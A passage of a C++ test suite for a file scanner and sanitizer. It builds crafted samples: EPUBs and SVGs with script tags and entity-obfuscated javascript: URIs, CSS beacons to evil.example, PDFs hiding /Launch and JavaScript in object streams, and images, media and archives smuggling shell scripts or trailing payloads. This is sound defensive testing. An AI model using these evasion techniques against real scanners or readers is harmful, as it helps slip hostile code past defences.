    CHECK(c3.count("PDF_LOCAL_FILE_URIS") == 1);
}

void test_sanitizer_abrupt_comment_style_entities_and_plain_zip_svg() {
    TempEnv env;
    // 1. EPUB with HTML5 abrupt-closing comment <!--><script>...</script>--> and entity-encoded style url()
    ZipWriter zw;
    zw.add_entry("mimetype", "application/epub+zip", ZipWriter::kStored);
    zw.add_entry("META-INF/container.xml", R"(<?xml version="1.0"?><container/>)");
    zw.add_entry("OEBPS/ch1.xhtml",
                 R"HTML(<html xmlns="http://www.w3.org/1999/xhtml"><body>)HTML"
                 R"HTML(<!--><script>alert(1)</script>-->)HTML"
                 R"HTML(<div style="background:&#x75;rl(http://evil.example/px.gif)">ok</div>)HTML"
                 R"HTML(<div style="background:\75 rl(javascript:alert(2))">ok2</div>)HTML"
                 R"HTML(</body></html>)HTML");
    std::string ep = (env.root / "abrupt.epub").string();
    zw.finish_to_file(ep);

    CHECK_EQ(scan_file(ep).verdict, Verdict::RED);
    auto res = sanitize_file(ep);
    CHECK(res.success);
    CHECK(res.after_report.has_value());
    CHECK_EQ(res.after_report->verdict, Verdict::GREEN);

    // 2. Plain ZIP containing malicious .svg must also be sanitized to GREEN
    ZipWriter pz;
    pz.add_entry("icon.svg", R"(<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script><rect/></svg>)");
    std::string zp = (env.root / "icons.zip").string();
    pz.finish_to_file(zp);

    CHECK_EQ(scan_file(zp).verdict, Verdict::RED);
    auto zres = sanitize_file(zp);
    CHECK(zres.success);
    CHECK(zres.after_report.has_value());
    CHECK_EQ(zres.after_report->verdict, Verdict::GREEN);
}

void test_detect_magic_utf8_boundary_bom_and_json_underflow() {
    // 1. Valid UTF-8 text with 2-byte char 'é' (C3 A9) spanning bytes 1023..1024 must be TEXT, not RAW_BINARY
    ByteVec utf8_split(1023, 'a');
    utf8_split.push_back(0xC3);
    utf8_split.push_back(0xA9);
    utf8_split.push_back('\n');
    CHECK_EQ(detect_magic(utf8_split), std::string("TEXT"));

    // 2. UTF-8 BOM + lowercase <!doctype html> or uppercase <SVG> must be XML_HTML
    ByteVec bom_html = {0xEF, 0xBB, 0xBF};
    ByteVec body = ascii_to_bytes("<!doctype html><html><body>hi</body></html>");
    bom_html.insert(bom_html.end(), body.begin(), body.end());
    CHECK_EQ(detect_magic(bom_html), std::string("XML_HTML"));

    CHECK_EQ(detect_magic(ascii_to_bytes("  <SVG></SVG>")), std::string("XML_HTML"));

    // 3. JSON underflow (1e-400) parses cleanly as 0.0; overflow (1e999) throws
    JsonValue tiny = JsonValue::parse("1e-400");
    CHECK(tiny.is_double());
    CHECK_EQ(tiny.as_double(), 0.0);

    bool overflow_threw = false;
    try {
        (void)JsonValue::parse("1e999");
    } catch (const std::exception&) {
        overflow_threw = true;
    }
    CHECK(overflow_threw);
}

void test_sanitizer_preserves_xhtml_backslashes_and_strips_image_metadata_and_svg() {
    TempEnv env;
    // 1. XHTML prose with backslashes + "url(foo)" must NOT corrupt C:\Users\test while <style> CSS escapes ARE sanitized
    ZipWriter zw;
    zw.add_entry("mimetype", "application/epub+zip", ZipWriter::kStored);
    zw.add_entry("META-INF/container.xml", R"(<?xml version="1.0"?><container/>)");
    zw.add_entry("OEBPS/ch1.xhtml",
                 R"HTML(<html xmlns="http://www.w3.org/1999/xhtml"><head>)HTML"
                 R"HTML(<style>body { background: \75 rl(http://evil.example/bg.png); }</style>)HTML"
                 R"HTML(</head><body><p>Path: C:\Users\alice and call url(local)</p></body></html>)HTML");
    std::string ep = (env.root / "prose.epub").string();
    zw.finish_to_file(ep);

    auto res = sanitize_file(ep);
    CHECK(res.success);
    CHECK_EQ(res.after_report->verdict, Verdict::GREEN);
    auto zf = ZipArchive::open_file(*res.output_path);
    CHECK(zf.has_value());
    std::string ch1;
    for (size_t i = 0; i < zf->entries().size(); ++i) {
        if (zf->entries()[i].filename == "OEBPS/ch1.xhtml") {
            ch1 = bytes_to_string(zf->read_entry(i).data);
        }
    }
    CHECK(ch1.find(R"(C:\Users\alice)") != std::string::npos);
    CHECK(ch1.find("evil.example") == std::string::npos);

    // 2. PNG with embedded executable inside tEXt chunk (RED) -> sanitized to GREEN
    const char raw_txt[] = "Comment\0#!/bin/sh\necho pwn\n";
    ByteVec png = {0x89, 'P', 'N', 'G', '\r', '\n', 0x1A, '\n'};
    uint32_t tlen = static_cast<uint32_t>(sizeof(raw_txt) - 1);
    png.push_back(static_cast<uint8_t>((tlen >> 24) & 0xFF));
    png.push_back(static_cast<uint8_t>((tlen >> 16) & 0xFF));
    png.push_back(static_cast<uint8_t>((tlen >> 8) & 0xFF));
    png.push_back(static_cast<uint8_t>(tlen & 0xFF));
    png.insert(png.end(), {'t', 'E', 'X', 't'});
    png.insert(png.end(), reinterpret_cast<const uint8_t*>(raw_txt),
               reinterpret_cast<const uint8_t*>(raw_txt) + tlen);
    png.insert(png.end(), {0, 0, 0, 0});
    png.insert(png.end(), {0, 0, 0, 0, 'I', 'E', 'N', 'D', 0xAE, 0x42, 0x60, 0x82});
    std::string p_png = env.write_file("meta_exec.png", png);
    CHECK_EQ(scan_file(p_png).verdict, Verdict::RED);
    auto s_png = sanitize_file(p_png);
    CHECK(s_png.success);
    CHECK_EQ(s_png.after_report->verdict, Verdict::GREEN);

    // 3. JPEG with embedded executable inside COM (FF FE) segment (RED) -> sanitized to GREEN
    ByteVec com_body = ascii_to_bytes("#!/bin/sh\nid\n");
    ByteVec jpg = {0xFF, 0xD8, 0xFF, 0xFE,
                   static_cast<uint8_t>(((com_body.size() + 2) >> 8) & 0xFF),
                   static_cast<uint8_t>((com_body.size() + 2) & 0xFF)};
    jpg.insert(jpg.end(), com_body.begin(), com_body.end());
    jpg.push_back(0xFF);
    jpg.push_back(0xD9);
    std::string p_jpg = env.write_file("com_exec.jpg", jpg);
    CHECK_EQ(scan_file(p_jpg).verdict, Verdict::RED);
    auto s_jpg = sanitize_file(p_jpg);
    CHECK(s_jpg.success);
    CHECK_EQ(s_jpg.after_report->verdict, Verdict::GREEN);

    // 4. Standalone SVG with <script> (RED) -> sanitized to GREEN
    std::string p_svg = env.write_str("bad.svg", R"(<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script><circle r="5"/></svg>)");
    CHECK_EQ(scan_file(p_svg).verdict, Verdict::RED);
    auto s_svg = sanitize_file(p_svg);
    CHECK(s_svg.success);
    CHECK_EQ(s_svg.after_report->verdict, Verdict::GREEN);
}

void test_pdf_objstm_chained_filters_and_indirect_uri() {
    TempEnv env;
    // Build an /ObjStm containing object 10 with /Launch, encoded with [/ASCII85Decode /FlateDecode]
    std::string objstm_plain = "10 0 <</S /Launch /F (evil.sh)>>";
    ByteVec flate = zlib_compress_bytes(objstm_plain);
    std::string a85;
    for (size_t i = 0; i < flate.size(); i += 4) {
        uint32_t v = 0;
        size_t cnt = std::min<size_t>(4, flate.size() - i);
        for (size_t k = 0; k < 4; ++k) {
            v = (v << 8) | (k < cnt ? flate[i + k] : 0u);
        }
        char digits[5];
        for (int k = 4; k >= 0; --k) {
            digits[k] = static_cast<char>('!' + (v % 85));
            v /= 85;
        }
        a85.append(digits, cnt + 1);
    }
    a85.append("~>");

    std::string pdf =
        "%PDF-1.7\n"
        "1 0 obj\n<< /Type /ObjStm /N 1 /First 5 /Filter [/ASCII85Decode /FlateDecode] /Length " +
        std::to_string(a85.size()) + " >>\nstream\n" + a85 + "\nendstream\nendobj\n"
        "2 0 obj\n<< /S /URI /URI 3 0 R >>\nendobj\n"
        "3 0 obj\n(\\152avascript:alert(1))\nendobj\n"
        "%%EOF\n";

    auto r = scan_file(env.write_str("objstm_chain.pdf", pdf));
    CHECK_EQ(r.verdict, Verdict::RED);
    auto codes = finding_codes(r);
    CHECK(codes.count("PDF_LAUNCH") == 1);
    CHECK(codes.count("PDF_JS_URI_LINKS") == 1);
}

void test_mp4_moov_udta_and_ogg_opustags_and_tar_metadata_bomb() {
    TempEnv env;
    // 1. MP4 with malicious shell script inside nested moov -> udta box
    ByteVec udta_payload = ascii_to_bytes("#!/bin/sh\necho hi\n");
    ByteVec udta_box = {0, 0, 0, static_cast<uint8_t>(8 + udta_payload.size()), 'u', 'd', 't', 'a'};
    udta_box.insert(udta_box.end(), udta_payload.begin(), udta_payload.end());
    ByteVec moov_box = {0, 0, 0, static_cast<uint8_t>(8 + udta_box.size()), 'm', 'o', 'o', 'v'};
    moov_box.insert(moov_box.end(), udta_box.begin(), udta_box.end());
    ByteVec mp4 = {0, 0, 0, 12, 'f', 't', 'y', 'p', 'i', 's', 'o', 'm'};
    mp4.insert(mp4.end(), moov_box.begin(), moov_box.end());

    auto r_mp4 = scan_file(env.write_file("nested_udta.mp4", mp4));
    CHECK_EQ(r_mp4.verdict, Verdict::RED);
    CHECK(finding_codes(r_mp4).count("MP4_BOX_EXEC") == 1);

    // 2. OGG with OpusTags comment header containing <script>
    const char raw_opus[] = "OpusTags\x04\x00\x00\x00test<script>alert(1)</script>";
    ByteVec opus_tags(reinterpret_cast<const uint8_t*>(raw_opus),
                      reinterpret_cast<const uint8_t*>(raw_opus) + sizeof(raw_opus) - 1);
    ByteVec ogg = {'O', 'g', 'g', 'S', 0x00, 0x02};
    ogg.insert(ogg.end(), 20, 0);
    ogg.push_back(0x01);
    ogg.push_back(static_cast<uint8_t>(opus_tags.size()));
    ogg.insert(ogg.end(), opus_tags.begin(), opus_tags.end());

    auto r_ogg = scan_file(env.write_file("tags.ogg", ogg));
    CHECK_EQ(r_ogg.verdict, Verdict::YELLOW);
    CHECK(finding_codes(r_ogg).count("OGG_METADATA_SCRIPT") == 1);

    // 3. TAR metadata-only ('x') bomb detection using custom tight TarReadOptions
    ByteVec meta_tar;
    ByteVec chunk(65536, ' ');
    for (int i = 0; i < 4; ++i) {
        append_tar_entry(meta_tar, "PaxHeaders/x", 'x', chunk);
    }
    finish_tar(meta_tar);
    TarReadOptions topts;
    topts.compressed_file_size = 100;
    topts.bomb_min_uncomp_bytes = 100000;
    topts.bomb_min_ratio = 100.0;
    TarReadResult tr = read_tar_buffer(meta_tar, topts);
    CHECK(tr.tar_bomb);
}

void test_sanitizer_style_tag_script_escape_and_png_custom_chunk_and_jpeg_adobe() {
    TempEnv env;
    // 1. XHTML <style><script>alert(1)</script></style> must NOT survive sanitization
    ZipWriter zw;
    zw.add_entry("mimetype", "application/epub+zip", ZipWriter::kStored);
    zw.add_entry("META-INF/container.xml", R"(<?xml version="1.0"?><container/>)");
    zw.add_entry("OEBPS/ch1.xhtml",
                 R"HTML(<html xmlns="http://www.w3.org/1999/xhtml"><head>)HTML"
                 R"HTML(<style><script>alert(1)</script>body { color: red; }</style>)HTML"
                 R"HTML(</head><body><p>Hello</p></body></html>)HTML");
    std::string ep = (env.root / "style_script.epub").string();
    zw.finish_to_file(ep);

    CHECK_EQ(scan_file(ep).verdict, Verdict::RED);
    auto res = sanitize_file(ep);
    CHECK(res.success);
    CHECK(res.after_report.has_value());
    CHECK_EQ(res.after_report->verdict, Verdict::GREEN);
    auto zf = ZipArchive::open_file(*res.output_path);
    CHECK(zf.has_value());
    std::string ch1;
    for (size_t i = 0; i < zf->entries().size(); ++i) {
        if (zf->entries()[i].filename == "OEBPS/ch1.xhtml") {
            ch1 = bytes_to_string(zf->read_entry(i).data);
        }
    }
    CHECK(ch1.find("<script") == std::string::npos);

    // 2. PNG with unknown custom ancillary chunk 'pWnD' carrying shell script -> RED, sanitized -> GREEN
    ByteVec custom_body = ascii_to_bytes("#!/bin/sh\nid\n");
    ByteVec png = {0x89, 'P', 'N', 'G', '\r', '\n', 0x1A, '\n'};
    uint32_t clen = static_cast<uint32_t>(custom_body.size());
    png.push_back(static_cast<uint8_t>((clen >> 24) & 0xFF));
    png.push_back(static_cast<uint8_t>((clen >> 16) & 0xFF));
    png.push_back(static_cast<uint8_t>((clen >> 8) & 0xFF));
    png.push_back(static_cast<uint8_t>(clen & 0xFF));
    png.insert(png.end(), {'p', 'W', 'n', 'D'});
    png.insert(png.end(), custom_body.begin(), custom_body.end());
    png.insert(png.end(), {0, 0, 0, 0});
    png.insert(png.end(), {0, 0, 0, 0, 'I', 'E', 'N', 'D', 0xAE, 0x42, 0x60, 0x82});
    std::string p_png = env.write_file("custom_chunk.png", png);
    auto r_png = scan_file(p_png);
    CHECK_EQ(r_png.verdict, Verdict::RED);
    CHECK(finding_codes(r_png).count("PNG_CUSTOM_CHUNK_EXEC") == 1);
    auto s_png = sanitize_file(p_png);
    CHECK(s_png.success);
    CHECK_EQ(s_png.after_report->verdict, Verdict::GREEN);

    // 3. JPEG with valid 12-byte Adobe APP14 (FF EE) + malicious COM -> preserves APP14, strips COM -> GREEN
    ByteVec com_body = ascii_to_bytes("#!/bin/sh\nid\n");
    ByteVec jpg = {0xFF, 0xD8,
                   // APP14: length=14 (2+12), "Adobe" + 7 bytes
                   0xFF, 0xEE, 0x00, 0x0E,
                   'A', 'd', 'o', 'b', 'e', 0x00, 0x64, 0x00, 0x00, 0x00, 0x00, 0x02,
                   // COM with executable payload
                   0xFF, 0xFE,
                   static_cast<uint8_t>(((com_body.size() + 2) >> 8) & 0xFF),
                   static_cast<uint8_t>((com_body.size() + 2) & 0xFF)};
    jpg.insert(jpg.end(), com_body.begin(), com_body.end());
    jpg.push_back(0xFF);
    jpg.push_back(0xD9);
    std::string p_jpg = env.write_file("adobe_cmyk.jpg", jpg);
    CHECK_EQ(scan_file(p_jpg).verdict, Verdict::RED);
    auto s_jpg = sanitize_file(p_jpg);
    CHECK(s_jpg.success);
    CHECK_EQ(s_jpg.after_report->verdict, Verdict::GREEN);
    ByteVec clean_jpg = read_file_bytes(*s_jpg.output_path);
    // Verify Adobe APP14 marker survived while COM was stripped
    const uint8_t adobe_sig[] = {0xFF, 0xEE, 0x00, 0x0E, 'A', 'd', 'o', 'b', 'e'};
    CHECK(find_bytes(clean_jpg.data(), clean_jpg.size(), adobe_sig, sizeof(adobe_sig)) != std::string::npos);
    const uint8_t com_sig[] = {0xFF, 0xFE};
    CHECK(find_bytes(clean_jpg.data(), clean_jpg.size(), com_sig, sizeof(com_sig)) == std::string::npos);
}

void test_pdf_uncompressed_objstm_and_zip_fake_eocd_and_stored_mismatch() {
    TempEnv env;
    // 1. Uncompressed /ObjStm (no /Filter key) containing /Launch MUST be detected as RED
    std::string objstm_plain = "10 0 <</S /Launch /F (evil.sh)>>";
    std::string pdf =
        "%PDF-1.7\n"
        "1 0 obj\n<< /Type /ObjStm /N 1 /First 5 /Length " +
        std::to_string(objstm_plain.size()) + " >>\nstream\n" + objstm_plain +
        "\nendstream\nendobj\n%%EOF\n";
    auto r_pdf = scan_file(env.write_str("raw_objstm.pdf", pdf));
    CHECK_EQ(r_pdf.verdict, Verdict::RED);
    CHECK(finding_codes(r_pdf).count("PDF_LAUNCH") == 1);

    // 2. ZIP with appended executable + fake trailing 22-byte PK\x05\x06 EOCD
    ZipWriter zw;
    zw.add_entry("readme.txt", "hello world\n");
    std::string zp = (env.root / "fake_eocd.zip").string();
    zw.finish_to_file(zp);
    ByteVec zbytes = read_file_bytes(zp);
    ByteVec payload = ascii_to_bytes("#!/bin/sh\necho pwn\n");
    zbytes.insert(zbytes.end(), payload.begin(), payload.end());
    // Fake EOCD pointing to bogus CD offset 0x00000001 with non-zero size
    ByteVec fake_eocd = {'P', 'K', 0x05, 0x06,
                         0, 0, 0, 0,
                         1, 0, 1, 0,
                         0x30, 0, 0, 0,
                         0x01, 0, 0, 0,
                         0, 0};
    zbytes.insert(zbytes.end(), fake_eocd.begin(), fake_eocd.end());
    std::string zp2 = env.write_file("fake_eocd_poly.zip", zbytes);
    auto r_zip = scan_file(zp2);
    CHECK_EQ(r_zip.verdict, Verdict::RED);
    CHECK(finding_codes(r_zip).count("ZIP_TRAILING_EXEC") == 1);

    // 3. ZIP STORED entry with mismatched CD compressed_size != uncompressed_size
    ZipWriter zw2;
    zw2.add_entry("a.txt", "1234567890", ZipWriter::kStored);
    std::string zp3 = (env.root / "stored_mismatch.zip").string();
    zw2.finish_to_file(zp3);
    ByteVec z3 = read_file_bytes(zp3);
    const uint8_t cd_sig[] = {'P', 'K', 0x01, 0x02};
    size_t cd_pos = find_bytes(z3.data(), z3.size(), cd_sig, sizeof(cd_sig));
    CHECK(cd_pos != std::string::npos);
    // CD uncompressed_size is at cd_pos + 24 (4 bytes LE); tamper to 99 != 10
    z3[cd_pos + 24] = 99;
    std::string zp3_bad = env.write_file("stored_mismatch_bad.zip", z3);
    auto r_z3 = scan_file(zp3_bad);
    CHECK(finding_codes(r_z3).count("ZIP_HEADER_MISMATCH") == 1);
}

void test_markup_entity_and_utf16_svg_and_tar_trailing_exec() {
    TempEnv env;
    // 1. EPUB with HTML-entity obfuscated javascript: URI
    ZipWriter zw;
    zw.add_entry("mimetype", "application/epub+zip", ZipWriter::kStored);
    zw.add_entry("META-INF/container.xml", R"(<?xml version="1.0"?><container/>)");
    zw.add_entry("OEBPS/ch1.xhtml",
                 R"HTML(<html xmlns="http://www.w3.org/1999/xhtml"><body>)HTML"
                 R"HTML(<a href="&#x6a;avascript:alert(1)">click</a>)HTML"
                 R"HTML(</body></html>)HTML");
    std::string ep = (env.root / "entity_js.epub").string();
    zw.finish_to_file(ep);
    auto r_ep = scan_file(ep);
    CHECK_EQ(r_ep.verdict, Verdict::RED);
    CHECK(finding_codes(r_ep).count("EPUB_JAVASCRIPT_URI") == 1);

    // 2. UTF-16 LE BOM standalone SVG containing <script>alert(1)</script>
    std::string svg_ascii = R"(<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>)";
    ByteVec svg_utf16 = {0xFF, 0xFE};
    for (char ch : svg_ascii) {
        svg_utf16.push_back(static_cast<uint8_t>(ch));
        svg_utf16.push_back(0x00);
    }
    auto r_svg = scan_file(env.write_file("utf16.svg", svg_utf16));
    CHECK_EQ(r_svg.verdict, Verdict::RED);
    CHECK(finding_codes(r_svg).count("MARKUP_SCRIPT_TAG") == 1);

    // 3. TAR with executable payload appended after two 512-byte zero EOF blocks
    ByteVec tar;
    append_tar_entry(tar, "hello.txt", '0', ascii_to_bytes("clean\n"));
    finish_tar(tar);
    ByteVec tail_exec = ascii_to_bytes("#!/bin/sh\necho pwn\n");
    tar.insert(tar.end(), tail_exec.begin(), tail_exec.end());
    auto r_tar = scan_file(env.write_file("trailing_exec.tar", tar));
    CHECK_EQ(r_tar.verdict, Verdict::RED);
    CHECK(finding_codes(r_tar).count("TAR_TRAILING_EXEC") == 1);
}

void test_pdf_unmatched_paren_embedded_endstream_objstm_dup_and_indirect_filter() {
    TempEnv env;
    // 1. Stray '(' after %PDF-1.7 MUST NOT blind direct object or trailer scanning
    std::string pdf1 =
        "%PDF-1.7\n"
        "(\n"
        "1 0 obj\n<< /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>\nendobj\n"
        "trailer << /Encrypt 2 0 R >>\n%%EOF\n";
    auto r1 = scan_file(env.write_str("stray_paren.pdf", pdf1));
    CHECK_EQ(r1.verdict, Verdict::RED);
    auto c1 = finding_codes(r1);
    CHECK(c1.count("PDF_JAVASCRIPT") == 1);
    CHECK(c1.count("PDF_ENCRYPTED") == 1);

    // 2. Duplicate inner_num inside /ObjStm MUST NOT overwrite/hide earlier /Launch object
    std::string objstm_dup = "10 0 10 31 <</S /Launch /F (evil.sh)>> <<>>";
    std::string pdf2 =
        "%PDF-1.7\n"
        "1 0 obj\n<< /Type /ObjStm /N 2 /First 12 /Length " +
        std::to_string(objstm_dup.size()) + " >>\nstream\n" + objstm_dup +
        "\nendstream\nendobj\n%%EOF\n";
    auto r2 = scan_file(env.write_str("dup_objstm.pdf", pdf2));
    CHECK_EQ(r2.verdict, Verdict::RED);
    CHECK(finding_codes(r2).count("PDF_LAUNCH") == 1);

    // 3. Stream containing literal "endstream" before payload MUST use direct /Length
    std::string raw_payload = "prefix endstream middle eval(1) suffix";
    std::string pdf3 =
        "%PDF-1.7\n"
        "1 0 obj\n<< /Length " + std::to_string(raw_payload.size()) + " >>\n"
        "stream\n" + raw_payload + "\nendstream\nendobj\n%%EOF\n";
    auto r3 = scan_file(env.write_str("lit_endstream.pdf", pdf3));
    CHECK_EQ(r3.verdict, Verdict::RED);
    CHECK(finding_codes(r3).count("PDF_SUSPICIOUS_SCRIPT_IN_STREAM") == 1);

    // 4. Indirect /Filter 5 0 R pointing to /FlateDecode stream with embedded shell script
    ByteVec flate = zlib_compress_bytes("#!/bin/sh\nid\n");
    std::string pdf4 =
        "%PDF-1.7\n"
        "5 0 obj\n/FlateDecode\nendobj\n"
        "1 0 obj\n<< /Filter 5 0 R /Length " + std::to_string(flate.size()) + " >>\n"
        "stream\n" + bytes_to_string(flate) + "\nendstream\nendobj\n%%EOF\n";
    auto r4 = scan_file(env.write_str("indirect_filter.pdf", pdf4));
    CHECK_EQ(r4.verdict, Verdict::RED);
    CHECK(finding_codes(r4).count("PDF_EMBEDDED_EXEC_IN_STREAM") == 1);
}

void test_zip_fake_empty_eocd_and_gzip_tar_trailing_exec_and_pax_global_meta() {
    TempEnv env;
    // 1. Malicious ZIP + appended exec + fake 22-byte EMPTY EOCD at EOF
    ZipWriter zw;
    zw.add_entry("bad.svg", R"(<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>)");
    std::string zp = (env.root / "base.zip").string();
    zw.finish_to_file(zp);
    ByteVec zbytes = read_file_bytes(zp);
    ByteVec payload = ascii_to_bytes("#!/bin/sh\necho pwn\n");
    zbytes.insert(zbytes.end(), payload.begin(), payload.end());
    // Fake empty EOCD: PK\x05\x06 + 18 zero bytes
    ByteVec empty_eocd(22, 0);
    empty_eocd[0] = 'P'; empty_eocd[1] = 'K'; empty_eocd[2] = 0x05; empty_eocd[3] = 0x06;
    zbytes.insert(zbytes.end(), empty_eocd.begin(), empty_eocd.end());
    auto r_zip = scan_file(env.write_file("fake_empty_eocd.zip", zbytes));
    CHECK_EQ(r_zip.verdict, Verdict::RED);
    auto cz = finding_codes(r_zip);
    CHECK(cz.count("ZIP_TRAILING_EXEC") == 1);
    CHECK(cz.count("EPUB_SCRIPT_TAG") == 1);

    // 2. Clean .tar.gz with executable appended directly after gzip trailer
    ByteVec tar;
    append_tar_entry(tar, "readme.txt", '0', ascii_to_bytes("ok\n"));
    finish_tar(tar);
    ByteVec gz = gzip_compress_bytes(tar);
    gz.insert(gz.end(), payload.begin(), payload.end());
    auto r_gz = scan_file(env.write_file("poly.tar.gz", gz));
    CHECK_EQ(r_gz.verdict, Verdict::RED);
    CHECK(finding_codes(r_gz).count("TAR_TRAILING_EXEC") == 1);

    // 3. TAR with global PAX ('g') setting size=4 followed by GNU longname ('L') > 4 bytes
    ByteVec ptar;
    std::string pax_g = "9 size=4\n";
    append_tar_entry(ptar, "pax_global_header", 'g', ascii_to_bytes(pax_g));
    std::string long_name = "dir/very_long_script_name_for_pax_test.sh";
    ByteVec long_name_bytes = ascii_to_bytes(long_name);
    long_name_bytes.push_back(0);
    append_tar_entry(ptar, "././@LongLink", 'L', long_name_bytes);
    append_tar_entry(ptar, "truncated", '0', ascii_to_bytes("echo"));
    finish_tar(ptar);
    auto r_ptar = scan_file(env.write_file("pax_g_meta.tar", ptar));
    auto cpt = finding_codes(r_ptar);
    CHECK(cpt.count("TAR_CORRUPT") == 0);
    CHECK(cpt.count("TAR_EXECUTABLE_ENTRY") == 1);
}

void test_html5_doctype_differential_entities_css_space_srcset_and_utf16_cdr() {
    TempEnv env;
    // 1. HTML5 DOCTYPE differential + leading-zero & semicolon-less entities + meta refresh + css url ( ) + srcset
    ZipWriter zw;
    zw.add_entry("mimetype", "application/epub+zip", ZipWriter::kStored);
    zw.add_entry("META-INF/container.xml", R"(<?xml version="1.0"?><container/>)");
    zw.add_entry("OEBPS/ch1.xhtml",
                 R"HTML(<!DOCTYPE html [><script>alert(1)</script>]>)HTML"
                 R"HTML(<!foo [><script>alert(2)</script>]>)HTML"
                 R"HTML(<html xmlns="http://www.w3.org/1999/xhtml"><head>)HTML"
                 R"HTML(<meta http-equiv="&#x72;efresh" content="0;url=javascript:alert(3)"/>)HTML"
                 R"HTML(</head><body>)HTML"
                 R"HTML(<a href="&#000000000000106;avascript:alert(1)">a1</a>)HTML"
                 R"HTML(<a href="&#106&#97&#118&#97&#115&#99&#114&#105&#112&#116&#58alert(2)">a2</a>)HTML"
                 R"HTML(<div style="background: url (http://evil.example/px.gif); width: expression (alert(4))">d</div>)HTML"
                 R"HTML(<img srcset="https://evil.example/track.png 1x" alt="x"/>)HTML"
                 R"HTML(</body></html>)HTML");
    std::string ep = (env.root / "diff_entities.epub").string();
    zw.finish_to_file(ep);

    auto before = scan_file(ep);
    CHECK_EQ(before.verdict, Verdict::RED);
    auto cb = finding_codes(before);
    CHECK(cb.count("EPUB_JAVASCRIPT_URI") == 1);
    CHECK(cb.count("EPUB_META_REFRESH") == 1);

    auto res = sanitize_file(ep);
    CHECK(res.success);
    CHECK(res.after_report.has_value());
    CHECK_EQ(res.after_report->verdict, Verdict::GREEN);
    auto zf = ZipArchive::open_file(*res.output_path);
    CHECK(zf.has_value());
    std::string ch1;
    for (size_t i = 0; i < zf->entries().size(); ++i) {
        if (zf->entries()[i].filename == "OEBPS/ch1.xhtml") {
            ch1 = bytes_to_string(zf->read_entry(i).data);
        }
    }
    CHECK(ch1.find("<script") == std::string::npos);
    CHECK(ch1.find("evil.example") == std::string::npos);
    CHECK(ch1.find("expression") == std::string::npos);

    // 2. UTF-16 LE BOM SVG renamed to .xml (no .svg ext) -> detected as XML_HTML & RED, sanitized to GREEN
    std::string svg_ascii = R"(<?xml version="1.0" encoding="UTF-16"?><svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script><rect/></svg>)";
    ByteVec svg_u16 = {0xFF, 0xFE};
    for (char ch : svg_ascii) {
        svg_u16.push_back(static_cast<uint8_t>(ch));
        svg_u16.push_back(0x00);
    }
    CHECK_EQ(detect_magic(svg_u16), std::string("XML_HTML"));
    std::string p_xml = env.write_file("icon.xml", svg_u16);
    auto r_xml = scan_file(p_xml);
    CHECK_EQ(r_xml.verdict, Verdict::RED);
    CHECK(finding_codes(r_xml).count("MARKUP_SCRIPT_TAG") == 1);
    auto s_xml = sanitize_file(p_xml);
    CHECK(s_xml.success);
    CHECK_EQ(s_xml.after_report->verdict, Verdict::GREEN);
}

void test_jpeg_app0_mp4_uuid_mkv_tags_ogg_multipage_json_ub_and_equivalent_inplace() {
    TempEnv env;
    // 1. JPEG with exec smuggled in APP0 (FF E0) + valid 14-byte JFIF APP0 -> RED, sanitized -> GREEN (JFIF kept)
    ByteVec app0_bad = ascii_to_bytes("#!/bin/sh\nid\n");
    ByteVec jpg = {0xFF, 0xD8,
                   // Standard 14-byte JFIF APP0 (len=16)
                   0xFF, 0xE0, 0x00, 0x10,
                   'J', 'F', 'I', 'F', 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, 0x00, 0x01, 0x00, 0x00,
                   // Secondary malicious APP0
                   0xFF, 0xE0,
                   static_cast<uint8_t>(((app0_bad.size() + 2) >> 8) & 0xFF),
                   static_cast<uint8_t>((app0_bad.size() + 2) & 0xFF)};
    jpg.insert(jpg.end(), app0_bad.begin(), app0_bad.end());
    jpg.push_back(0xFF);
    jpg.push_back(0xD9);
    std::string p_jpg = env.write_file("app0_exec.jpg", jpg);
    auto r_jpg = scan_file(p_jpg);
    CHECK_EQ(r_jpg.verdict, Verdict::RED);
    CHECK(finding_codes(r_jpg).count("JPEG_METADATA_EXEC") == 1);
    auto s_jpg = sanitize_file(p_jpg);
    CHECK(s_jpg.success);
    CHECK_EQ(s_jpg.after_report->verdict, Verdict::GREEN);
    ByteVec clean_jpg = read_file_bytes(*s_jpg.output_path);
    const uint8_t jfif_sig[] = {0xFF, 0xE0, 0x00, 0x10, 'J', 'F', 'I', 'F', 0x00};
    CHECK(find_bytes(clean_jpg.data(), clean_jpg.size(), jfif_sig, sizeof(jfif_sig)) != std::string::npos);

    // 2. MP4 with executable inside top-level 'uuid' box
    ByteVec uuid_body(16, 0xAA);
    ByteVec sh = ascii_to_bytes("#!/bin/sh\nid\n");
    uuid_body.insert(uuid_body.end(), sh.begin(), sh.end());
    ByteVec mp4 = {0, 0, 0, 12, 'f', 't', 'y', 'p', 'i', 's', 'o', 'm',
                   0, 0, 0, static_cast<uint8_t>(8 + uuid_body.size()), 'u', 'u', 'i', 'd'};
    mp4.insert(mp4.end(), uuid_body.begin(), uuid_body.end());
    auto r_mp4 = scan_file(env.write_file("uuid_exec.mp4", mp4));
    CHECK_EQ(r_mp4.verdict, Verdict::RED);
    CHECK(finding_codes(r_mp4).count("MP4_BOX_EXEC") == 1);

    // 3. MKV with executable inside Tags (0x1254C367)
    ByteVec mkv = {0x1A, 0x45, 0xDF, 0xA3, 0x88,
                   0x42, 0x82, 0x84, 'w', 'e', 'b', 'm', 0x00,
                   0x18, 0x53, 0x80, 0x67,
                   static_cast<uint8_t>(0x80 | (5 + sh.size())),
                   0x12, 0x54, 0xC3, 0x67,
                   static_cast<uint8_t>(0x80 | sh.size())};
    mkv.insert(mkv.end(), sh.begin(), sh.end());
    auto r_mkv = scan_file(env.write_file("tags_exec.mkv", mkv));
    CHECK_EQ(r_mkv.verdict, Verdict::RED);
    CHECK(finding_codes(r_mkv).count("MKV_TAGS_EXEC") == 1);

    // 4. Multi-page OGG Vorbis comment with <script> on continuation page 2
    ByteVec p1_payload = {0x03, 'v', 'o', 'r', 'b', 'i', 's'};
    p1_payload.resize(255, 'A');
    ByteVec p2_payload = ascii_to_bytes("<script>alert(1)</script>");
    ByteVec ogg;
    // Page 0: Vorbis comment start (1 segment of 255 -> continues to next page)
